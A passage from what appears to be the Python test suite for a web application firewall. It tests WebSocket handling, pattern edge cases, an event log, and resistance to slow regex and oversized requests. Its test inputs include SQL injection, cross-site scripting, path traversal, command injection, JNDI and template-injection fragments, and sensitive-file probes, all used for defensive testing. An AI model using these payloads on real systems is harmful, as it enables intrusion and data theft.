        own_page = [(b"sec-fetch-site", b"same-origin"), (b"sec-fetch-mode", b"websocket"),
                    (b"sec-fetch-dest", b"websocket"), (b"origin", b"https://shop.example")]
        for _ in range(3):
            reached, types, _ = self.connect(s, "192.0.2.250", query=b"room=7&id=5", extra=own_page)
            self.assertEqual((reached, types), (["websocket"], ["websocket.accept"]))
        self.assertIn("192.0.2.250", s._tracks)                   # the site's own script: scored as the visitor's own

    def test_monitor_mode_lets_the_handshake_through(self):
        s, _ = shield(mode="monitor")
        reached, types, _ = self.connect(s, "203.0.113.123", ua="sqlmap/1.9")
        self.assertEqual((reached, types), (["websocket"], ["websocket.accept"]))

    def test_other_scopes_are_passed_on(self):
        reached = []

        async def app(scope, receive, send):
            reached.append(scope["type"])

        asyncio.run(ShieldASGI(app, shield()[0])({"type": "lifespan"}, None, None))
        self.assertEqual(reached, ["lifespan"])


class TextEdges(unittest.TestCase):
    """Where reading text the way Python does decides the outcome. Ports
    follow spec/SPEC.md's porting notes; these cases put it in the vectors."""

    def test_a_newline_at_the_end_does_not_hide_a_name(self):
        s, _ = shield()
        d = s.check("192.0.2.150", "GET", "/id_rsa%0A", headers=BROWSER)   # $ matches before a final newline
        self.assertIn("decoy:sensitive-file-probe", d.hits)

    def test_names_are_whole_words_in_any_script(self):
        s, _ = shield()
        self.assertIn("decoy:sensitive-file-probe", s.check("192.0.2.151", "GET", "/.env.local", headers=BROWSER).hits)
        self.assertEqual(s.check("192.0.2.152", "GET", "/.env%C3%A9", headers=BROWSER).hits, [])   # é: no boundary

    def test_cadence_turns_on_the_spread_of_the_gaps(self):
        for spread, flagged in ((0.34, True), (0.36, False)):           # the limit is a 0.35 coefficient of variation
            s, c = shield()
            hits = []
            for i in range(40):
                c.t += 1.0 + (spread if i % 2 else -spread)
                hits += s.check("203.0.113.160", "GET", "/api/items", headers=BROWSER).hits
            self.assertEqual("behavior:metronomic-cadence" in hits, flagged, spread)

    def test_ipv6_networks_are_written_in_canonical_form(self):
        s, _ = shield()
        for addr in ("2001:db8:0:5::1", "2001:0:0:5:1::", "2001:db8:a:0:ffff::1", "2001:DB8:B::1"):
            s.check(addr, "GET", "/", headers={"User-Agent": "sqlmap/1.9"})
        self.assertEqual(sorted(s.blocklist()),
                         ["2001:0:0:5::/64", "2001:db8:0:5::/64", "2001:db8:a::/64", "2001:db8:b::/64"])


# Starts of SQL, markup and paths that a pattern can almost match, and runs to
# follow them: the same lists are in every port's cost test.
LEADS = ["'", '"', "' or", "' or 1", "' or true", "' or '", "' )", "' ) or", "' or (", "union select a", "union select 1",
         "or", "1", "<script", "javascript:", "../", "${", "{{"]
RUNS = [" ", "\t", "\n", ")", ") ", " )", "(", "1", "'"]


class EventChain(unittest.TestCase):
    """The tamper-evident log (event_chain, see tests/test_evidence.py)
    changes what is written, never what is decided."""

    def test_settings(self):
        self.assertFalse(Config().event_chain)
        with self.assertRaisesRegex(ValueError, "event_chain_secret needs event_chain"):
            Config(event_chain_secret="chain-key")
        Config(event_chain=True, event_chain_secret="chain-key")

    def test_decisions_are_the_same(self):
        for kw in ({}, {"event_chain": True}, {"event_chain": True, "event_chain_secret": "chain-key"}):
            s, c = shield(**kw)
            self.assertEqual(s.check("203.0.113.60", "GET", "/", "", {"User-Agent": "sqlmap/1.8.4#stable"}).action,
                             "block", kw)
            c.t += 1
            self.assertEqual(s.check("203.0.113.61", "GET", "/", "", BROWSER).action, "pass", kw)


class Cost(unittest.TestCase):
    """The shield reads attacker-controlled text on every request, so no input
    may make that slow. Budgets are several times what a linear scan needs."""
    BUDGET = 0.25

    def timed(self, fn):
        best = None
        for _ in range(2):                        # best of two: ignore a scheduling hiccup
            t0 = time.perf_counter()
            fn()
            took = time.perf_counter() - t0
            best = took if best is None else min(best, took)
            if best < self.BUDGET:
                break
        return best

    def test_every_pattern_scans_in_linear_time(self):
        patterns = [("HARD_UA " + label, rx) for rx, _, label in signatures.HARD_UA]
        patterns += [("SOFT_UA " + label, rx) for rx, _, label in signatures.SOFT_UA]
        patterns += [(label, rx) for rx, label in signatures.PAYLOADS + signatures.OOB]
        patterns += [(name, rx) for name, rx in vars(signatures).items() if isinstance(rx, re.Pattern)]
        self.assertGreaterEqual(len(patterns), 26)
        # Repeated fragments each pattern almost matches: the shape that makes a
        # backtracking engine retry from every position.
        atoms = ["a", "db", "a-", "a.", "/", " ", "\n", "\r\n ", "; ", ";\n", "/*", "/* a ", "*/", "' or ", "{{ ", " on",
                 " onmouse", "#{1", "${T", "../", "..\\", "javascript:", "javascript: ", "<script>", "<script ",
                 "' and '1", "' or 1 ", "union select ", "1 union select ", "sleep(", "<iframe ", "<x onclick=",
                 "1", "mozilla/5.0 ", "ARTEX-Assessment/1 ", "union ", "union all ",
                 "' ", "' or ", "sleep ( ", "; ", "| cat ", "{{1 ", "${ ", "<%= 1", "on", "onload ", "<svg",
                 "backup.", "/wp-config.php.a", "/swagger/", "/admin/", "x.oast", "-.", "curl/",
                 ".pkl", "/__pycache__/a.pyc", "backup/", "/static/models/", "0123456789abcdef", "a" * 43 + "-",
                 "AWS ", "AWS a", "AWS4-HMAC-SHA256", ".s3", "s3.", "s3", ".", "..", "..\ufffd", "//", "file:/"]
        slow = []
        for name, rx in patterns:
            for atom in atoms:
                text = atom * (30000 // len(atom))
                for subject in (text, "/" + text + "!"):
                    took = self.timed(lambda: (rx.search(subject), rx.match(subject)))
                    if took >= self.BUDGET:
                        slow.append(f"{name} on {atom!r} x {len(subject) // len(atom)}: {took:.2f} s")
            # Something a pattern almost matches, then one long run: a run that
            # two quantifiers can share (\s*\)?\s*) is retried split every way.
            for lead in LEADS:
                for run in RUNS:
                    subject = lead + run * (30000 // len(run)) + "!"
                    took = self.timed(lambda: rx.search(subject))
                    if took >= self.BUDGET:
                        slow.append(f"{name} on {lead!r} + {run!r} x {30000 // len(run)}: {took:.2f} s")
        self.assertEqual(slow, [])

    def test_oversized_requests_are_checked_quickly(self):
        s, _ = shield()
        padded = dict(BROWSER, **{f"X-Pad-{i}": "a" * 8000 for i in range(60)})
        cases = {"60 padded headers": lambda: s.check("192.0.2.90", "GET", "/", "", padded),
                 "8000-character path": lambda: s.check("192.0.2.91", "GET", "/" + "db" * 4000 + "!", "", BROWSER),
                 "60000-character query": lambda: s.check("192.0.2.92", "GET", "/", "a" * 60000, BROWSER),
                 "20000 query parameters": lambda: s.check("192.0.2.93", "GET", "/", "a=b&" * 20000, BROWSER),
                 "a quote, then 60000 spaces": lambda: s.check("192.0.2.97", "GET", "/", "q='+or" + "+" * 60000, BROWSER),
                 "8000-character user agent": lambda: s.check(
                     "192.0.2.94", "GET", "/", "", {"User-Agent": "Mozilla/5.0 " * 660}),
                 "8000-character referer": lambda: s.check(
                     "192.0.2.95", "GET", "/", "", dict(BROWSER, Host="shop.example", Referer="https://" + "a." * 4000))}
        for name, fn in cases.items():
            self.assertLess(self.timed(fn), self.BUDGET, name)

    def test_hostile_bodies_are_read_in_linear_time(self):
        s, _ = shield(mode="monitor", inspect_body=True, inspect_body_limit=65536, encoding_probes=True)
        form, js, multi = "application/x-www-form-urlencoded", "application/json", "multipart/form-data; boundary=B"
        every = "x=1'+or+'1'%3d'1&y=<script>a()</script>&z=../../../etc&w=;cat+/x&v={{7*7}}&u=${jndi:a}"
        cases = [(form, "", "a&", ""), (form, "", "%27&", ""), (form, "", "a=1&", every), (form, "m=", "' or ", ""),
                 (js, "", '{"a":', ""), (js, "", "[", ""), (js, "", '"a",', ""), (js, '"', "\\u0027", ""),
                 (js, '"', "\\", ""), (multi, "--B\nA: b", "\n c", "\n\n1"), (multi, "", "\n--B\n\n", ""),
                 (multi, "", "\n--B\nContent-Disposition: form-data; name=a\n\n1", ""),
                 (js + ";" * 60000 + "a=b", "", "{}", ""), (js + ';a="' + "\\" * 60000, "", "{}", ""),
                 (js, '"', "\\\\", ""), (js, "", '"b","a",', ""), (multi, "", "\ncontent-disposition ", ""),
                 (multi, "", "\nContent-Disposition:" + " " * 99, ""), (js + "; charset =" * 5000, "", "{}", ""),
                 (js + " " * 60000 + "x", "", "{}", ""), (form + "; charset=utf-16", "", "a&", "")]
        for kind, lead, atom, tail in cases:
            body = (lead + atom * ((65536 - len(lead) - len(tail)) // len(atom)) + tail).encode()
            took = self.timed(lambda: s.check("192.0.2.99", "POST", "/", "", dict(BROWSER, **{"Content-Type": kind}), body))
            self.assertLess(took, 2 * self.BUDGET, (kind[:60], lead, atom))

    def test_a_track_stays_small_however_it_is_filled(self):
        # Whoever holds a /48 can make max_tracks of these, so each must stay
        # small: a full request history, and 200 long missing paths, in a few KB.
        import sys
        from collections import deque

        def size(value):
            n = sys.getsizeof(value)                  # an array's numbers are in its own size
            if isinstance(value, dict):
                n += sum(sys.getsizeof(k) + sys.getsizeof(v) for k, v in value.items())
            elif isinstance(value, (deque, list)):
                n += sum(sys.getsizeof(v) for v in value)
            return n
        s, c = shield(enum_404_threshold=10 ** 6, slow_enum_budget=0)
        for _ in range(240):
            c.t += 0.3
            s.check("192.0.2.150", "GET", "/", headers=BROWSER)
        for j in range(200):
            s.observe("192.0.2.150", f"/{j:04d}" + "a" * 15000, 404)
        t = s._tracks["192.0.2.150"]
        self.assertEqual(len(t.times), 240)
        held = sys.getsizeof(t) + sum(size(getattr(t, name)) for name in t.__slots__)
        self.assertLess(held, 8 * 1024)                   # it was 42 KB as deques and an OrderedDict

    def test_request_scanning_does_not_hold_the_lock(self):
        # Decoding and pattern matching depend only on the request. Doing them
        # under the lock would make every other request wait behind a slow one.
        s, _ = shield()
        free, real = [], core._decode

        def decode_and_probe(text):
            def probe():
                got = s._lock.acquire(blocking=False)
                if got:
                    s._lock.release()
                free.append(got)
            other = threading.Thread(target=probe)
            other.start()
            other.join()
            return real(text)

        with mock.patch.object(core, "_decode", decode_and_probe):
            d = s.check("203.0.113.18", "GET", "/search", "q=1%27%20UNION%20SELECT%201", BROWSER)
        self.assertIn("payload:sqli", d.hits)
        self.assertTrue(free and all(free), free)


if __name__ == "__main__":
    unittest.main()
